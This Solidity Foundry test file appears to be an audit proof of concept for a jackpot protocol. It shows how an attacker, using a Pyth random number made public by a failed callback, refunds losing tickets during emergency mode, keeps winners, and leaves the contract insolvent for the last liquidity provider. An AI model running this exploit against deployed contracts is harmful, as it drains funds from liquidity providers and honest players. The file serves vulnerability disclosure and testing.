// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import {Jackpot} from "../../contracts/Jackpot.sol";
import {JackpotLPManager} from "../../contracts/JackpotLPManager.sol";
import {JackpotTicketNFT} from "../../contracts/JackpotTicketNFT.sol";
import {GuaranteedMinimumPayoutCalculator} from "../../contracts/GuaranteedMinimumPayoutCalculator.sol";
import {ScaledEntropyProvider} from "../../contracts/ScaledEntropyProvider.sol";
import {USDCMock} from "../../contracts/mocks/USDCMock.sol";
import {IJackpot} from "../../contracts/interfaces/IJackpot.sol";
import {IJackpotLPManager} from "../../contracts/interfaces/IJackpotLPManager.sol";
import {IJackpotTicketNFT} from "../../contracts/interfaces/IJackpotTicketNFT.sol";
import {IScaledEntropyProvider} from "../../contracts/interfaces/IScaledEntropyProvider.sol";
import {IPayoutCalculator} from "../../contracts/interfaces/IPayoutCalculator.sol";
import {FisherYatesRejection} from "../../contracts/lib/FisherYatesWithRejection.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// Minimal model of Pyth Entropy v2 callback semantics:
/// - the keeper reveals with the request's gas limit; if the consumer callback reverts the request is
///   marked CALLBACK_FAILED, the random number is emitted (public) and the request is kept;
/// - anyone can later re-execute the callback (revealWithCallback retry) with all remaining gas.
contract PythEntropyV2Mock {
    enum Status { NONE, REQUESTED, CALLBACK_FAILED, DONE }
    struct Req { address consumer; address provider; uint32 gasLimit; Status status; bytes32 rand; }
    mapping(uint64 => Req) public reqs;
    uint64 public next = 1;
    event CallbackFailed(uint64 indexed sequence, bytes32 randomNumber, bytes reason);
    event Revealed(uint64 indexed sequence, bytes32 randomNumber);

    function getFeeV2(address, uint32 gasLimit) external pure returns (uint128) { return 1 + uint128(gasLimit) * 1e7; }

    function requestV2(address provider, uint32 gasLimit) external payable returns (uint64 seq) {
        seq = next++;
        reqs[seq] = Req(msg.sender, provider, gasLimit, Status.REQUESTED, 0);
    }

    function _call(Req storage r, uint64 seq, bytes32 rand, uint256 gasToUse) internal returns (bool ok, bytes memory ret) {
        (ok, ret) = r.consumer.call{gas: gasToUse}(
            abi.encodeWithSignature("_entropyCallback(uint64,address,bytes32)", seq, r.provider, rand));
    }

    /// keeper delivery; `gasToUse` models the gas the callback actually gets
    function reveal(uint64 seq, bytes32 rand, uint256 gasToUse) external {
        Req storage r = reqs[seq];
        require(r.status == Status.REQUESTED, "not requested");
        (bool ok, bytes memory ret) = _call(r, seq, rand, gasToUse);
        if (ok) { r.status = Status.DONE; emit Revealed(seq, rand); }
        else { r.status = Status.CALLBACK_FAILED; r.rand = rand; emit CallbackFailed(seq, rand, ret); }
    }

    /// permissionless retry of a failed callback
    function retry(uint64 seq) external {
        Req storage r = reqs[seq];
        require(r.status == Status.CALLBACK_FAILED, "not failed");
        (bool ok, bytes memory ret) = _call(r, seq, r.rand, gasleft() - 50_000);
        if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
        r.status = Status.DONE;
        emit Revealed(seq, r.rand);
    }
}

contract GBLH1Test is Test {
    Jackpot jp; JackpotLPManager lpm; JackpotTicketNFT nft; GuaranteedMinimumPayoutCalculator calc;
    ScaledEntropyProvider sep; PythEntropyV2Mock pyth; USDCMock usdc;

    address LP1 = makeAddr("lp1");          // stays in the pool
    address LP2 = makeAddr("lp2");          // exits through emergencyWithdrawLP
    address ATT = makeAddr("attacker");     // ticket holder exploiting public randomness
    address VIC = makeAddr("victim");       // honest ticket holder
    address REF = makeAddr("referrer");
    address FEE = makeAddr("protocolFee");
    bytes32 constant R = keccak256("pyth-random-number-drawing-1");

    uint256[] attIds; uint256[] attPacked;
    uint256[] vicIds;

    function _deploy() internal {
        usdc = new USDCMock(1e30, "USDC", "USDC");
        pyth = new PythEntropyV2Mock();
        sep = new ScaledEntropyProvider(address(pyth), address(0xBEEF));
        jp = new Jackpot(86400, 30, 5, 3e17, 2e17, 65e15, 5e16, 1e16, 1e6, 1e6, 5, 1000000);
        lpm = new JackpotLPManager(IJackpot(address(jp)));
        nft = new JackpotTicketNFT(IJackpot(address(jp)));
        bool[12] memory tiers; uint256[12] memory w;
        for (uint i = 2; i < 12; i++) tiers[i] = true;
        w[11] = 5e17; w[10]=1e17; w[9]=1e17; w[8]=1e17; w[7]=5e16; w[6]=5e16; w[5]=5e16; w[4]=5e16;
        calc = new GuaranteedMinimumPayoutCalculator(IJackpot(address(jp)), 1e6, 2e17, tiers, w);
        jp.initialize(IERC20(address(usdc)), IJackpotLPManager(address(lpm)), IJackpotTicketNFT(address(nft)), IScaledEntropyProvider(address(sep)), IPayoutCalculator(address(calc)));
        jp.initializeLPDeposits(1e15);
        jp.setProtocolFeeAddress(FEE);
        _fund(LP1, 900_000e6); _fund(LP2, 100_000e6); _fund(ATT, 10_000e6); _fund(VIC, 10_000e6);
        vm.prank(LP1); jp.lpDeposit(900_000e6);
        vm.prank(LP2); jp.lpDeposit(100_000e6);
        jp.initializeJackpot(block.timestamp + 100);
    }

    function _fund(address a, uint256 amt) internal {
        usdc.transfer(a, amt);
        vm.prank(a); usdc.approve(address(jp), type(uint256).max);
    }

    function _buy(address who, uint256 n, uint256 salt, bool att) internal {
        uint8 bbm = jp.getDrawingState(1).bonusballMax;
        address[] memory refs = new address[](1); refs[0] = REF;
        uint256[] memory split = new uint256[](1); split[0] = 1e18;
        for (uint256 b = 0; b < n / 100; b++) {
            IJackpot.Ticket[] memory t = new IJackpot.Ticket[](100);
            for (uint i = 0; i < 100; i++) {
                uint256 seed = uint256(keccak256(abi.encode(salt, b, i)));
                uint256[] memory nn = FisherYatesRejection.draw(1, 30, 5, seed);
                uint8[] memory n8 = new uint8[](5);
                for (uint j = 0; j < 5; j++) n8[j] = uint8(nn[j]);
                t[i] = IJackpot.Ticket(n8, uint8(1 + (seed >> 128) % bbm));
            }
            vm.prank(who);
            uint256[] memory ids = jp.buyTickets(t, who, refs, split, bytes32(0));
            for (uint i = 0; i < ids.length; i++) {
                if (att) { attIds.push(ids[i]); attPacked.push(nft.getTicketInfo(ids[i]).packedTicket); }
                else vicIds.push(ids[i]);
            }
        }
    }

    /// attacker-side computation from the PUBLIC random number (same mapping as ScaledEntropyProvider)
    function _tierFromPublicRandom(uint256 packed) internal view returns (uint256) {
        uint8 bbm = jp.getDrawingState(1).bonusballMax;
        uint256[] memory wn = FisherYatesRejection.draw(1, 30, 5, uint256(R));
        uint256 wb = FisherYatesRejection.draw(1, bbm, 1, uint256(R))[0];
        uint256 matches;
        for (uint j = 0; j < 5; j++) if ((packed >> wn[j]) & 1 == 1) matches++;
        return 2 * matches + ((packed >> (wb + 30)) & 1);
    }

    /// common prefix: drawing locked, callback fails (random number now public), owner enables emergency mode
    function _setupStuckDrawing() internal {
        _deploy();
        _buy(ATT, 1000, 1, true);
        _buy(VIC, 200, 2, false);
        vm.warp(block.timestamp + 200);
        vm.deal(address(this), 1 ether);
        jp.runJackpot{value: 1 ether}();
        assertTrue(jp.getDrawingState(1).jackpotLock);
        // keeper delivers with insufficient gas for the Jackpot callback -> CALLBACK_FAILED, R public
        pyth.reveal(1, R, 300_000);
        (, , , PythEntropyV2Mock.Status st, bytes32 pub) = pyth.reqs(1);
        assertEq(uint8(st), uint8(PythEntropyV2Mock.Status.CALLBACK_FAILED));
        assertEq(pub, R);
        assertEq(jp.currentDrawingId(), 1);
        // documented last resort
        jp.enableEmergencyMode();
    }

    receive() external payable {}

    function _lpValue(address lp) internal view returns (uint256) {
        JackpotLPManager.LPValueBreakdown memory b = lpm.getLPValueBreakdown(lp);
        return b.activeDeposits + b.pendingDeposits + b.pendingWithdrawals + b.claimableWithdrawals;
    }

    function test_GBLH1_emergencyRefundThenRetriedCallback_insolvent() public {
        _setupStuckDrawing();
        // what the attacker gets in the honest emergency outcome (refund of every ticket)
        uint256 attIfAllRefunded = usdc.balanceOf(ATT) + attIds.length * 1e6 * (1e18 - 65e15) / 1e18;

        // attacker simulates the settlement off-chain with the PUBLIC random number (snapshot/revert) to
        // learn each tier's payout, then refunds every ticket whose payout is below the refund amount
        uint256[12] memory tierPay;
        {
            uint256 snap = vm.snapshotState();
            pyth.retry(1);
            for (uint t = 0; t < 12; t++) tierPay[t] = calc.getTierPayout(1, t);
            vm.revertToState(snap);
        }
        uint256 refundPer = 1e6 * (1e18 - 65e15) / 1e18;
        uint256[] memory losers = new uint256[](attIds.length);
        uint256 nl; uint256[] memory keep = new uint256[](attIds.length); uint256 nk;
        for (uint i = 0; i < attIds.length; i++) {
            uint256 pay = tierPay[_tierFromPublicRandom(attPacked[i])];
            if (pay - pay * 5e16 / 1e18 <= refundPer) losers[nl++] = attIds[i];
            else keep[nk++] = attIds[i];
        }
        assembly { mstore(losers, nl) mstore(keep, nk) }
        uint256 balBefore = usdc.balanceOf(address(jp));
        vm.prank(ATT); jp.emergencyRefundTickets(losers);
        uint256 refunded = balBefore - usdc.balanceOf(address(jp));
        // LP2 exits at acc[0] before the drawing's result is booked
        vm.prank(LP2); jp.emergencyWithdrawLP();
        uint256 lp2Out = usdc.balanceOf(LP2);

        uint256 lpEarningsBooked = jp.getDrawingState(1).lpEarnings;
        // anyone retries the failed Pyth callback: it settles drawing 1 even in emergency mode
        vm.prank(makeAddr("anyone")); pyth.retry(1);
        assertEq(jp.currentDrawingId(), 2, "drawing 1 settled after emergency refunds");
        assertTrue(jp.emergencyMode());

        // attacker claims the kept winners
        if (nk > 0) { vm.prank(ATT); jp.claimWinnings(keep); }
        uint256 attEnd = usdc.balanceOf(ATT);

        // remaining obligations
        uint256[] memory vt = jp.getTicketTierIds(vicIds);
        uint256 vicOwed;
        uint256 nv;
        for (uint i = 0; i < vt.length; i++) {
            uint256 p = calc.getTierPayout(1, vt[i]);
            if (p > 0) { vicOwed += p - p * 5e16 / 1e18; nv++; }
        }
        uint256 refOwed = jp.referralFees(REF);
        uint256 lp1Owed = _lpValue(LP1);
        uint256 owed = vicOwed + refOwed + lp1Owed;
        uint256 bal = usdc.balanceOf(address(jp));

        emit log_named_uint("attacker tickets bought", attIds.length);
        emit log_named_uint("attacker losing tickets refunded", nl);
        emit log_named_uint("attacker winning tickets kept", nk);
        emit log_named_uint("USDC refunded during emergency", refunded);
        emit log_named_uint("lpEarnings[1] used at settlement (incl. refunded)", lpEarningsBooked);
        emit log_named_uint("protocol fee paid at settlement", usdc.balanceOf(FEE));
        emit log_named_uint("LP2 emergency exit at acc[0]", lp2Out);
        emit log_named_uint("attacker USDC if all tickets refunded (control)", attIfAllRefunded);
        emit log_named_uint("attacker end", attEnd);
        emit log_named_uint("victim winning tickets", nv);
        emit log_named_uint("owed: victim winnings", vicOwed);
        emit log_named_uint("owed: referral fees", refOwed);
        emit log_named_uint("owed: LP1 value", lp1Owed);
        emit log_named_uint("owed total", owed);
        emit log_named_uint("contract USDC balance", bal);
        emit log_named_uint("SHORTFALL", owed > bal ? owed - bal : 0);

        assertGt(attEnd, attIfAllRefunded, "risk-free option: attacker beats full refund");
        assertGt(owed, bal, "insolvent: obligations exceed USDC held");

        // everyone else gets paid first; the last remaining LP cannot exit
        if (nv > 0) {
            uint256[] memory vw = new uint256[](nv); uint256 k;
            for (uint i = 0; i < vt.length; i++) if (calc.getTierPayout(1, vt[i]) > 0) vw[k++] = vicIds[i];
            vm.prank(VIC); jp.claimWinnings(vw);
        }
        vm.prank(REF); jp.claimReferralFees();
        emit log_named_uint("balance left for LP1", usdc.balanceOf(address(jp)));
        vm.prank(LP1);
        vm.expectRevert();
        jp.emergencyWithdrawLP();
    }

    /// Control: same stuck drawing + emergency mode, but the callback is never retried.
    /// Every holder refunds, both LPs exit, referrer claims: all paid, contract stays solvent.
    function test_control_noRetry_solvent() public {
        _setupStuckDrawing();
        vm.prank(ATT); jp.emergencyRefundTickets(attIds);
        vm.prank(VIC); jp.emergencyRefundTickets(vicIds);
        vm.prank(LP2); jp.emergencyWithdrawLP();
        vm.prank(REF); jp.claimReferralFees();
        uint256 lp1Owed = _lpValue(LP1);
        uint256 bal = usdc.balanceOf(address(jp));
        emit log_named_uint("control: LP1 owed", lp1Owed);
        emit log_named_uint("control: contract balance", bal);
        assertGe(bal, lp1Owed);
        vm.prank(LP1); jp.emergencyWithdrawLP();
        assertEq(usdc.balanceOf(LP1), 900_000e6);
        emit log_named_uint("control: dust left", usdc.balanceOf(address(jp)));
    }
}
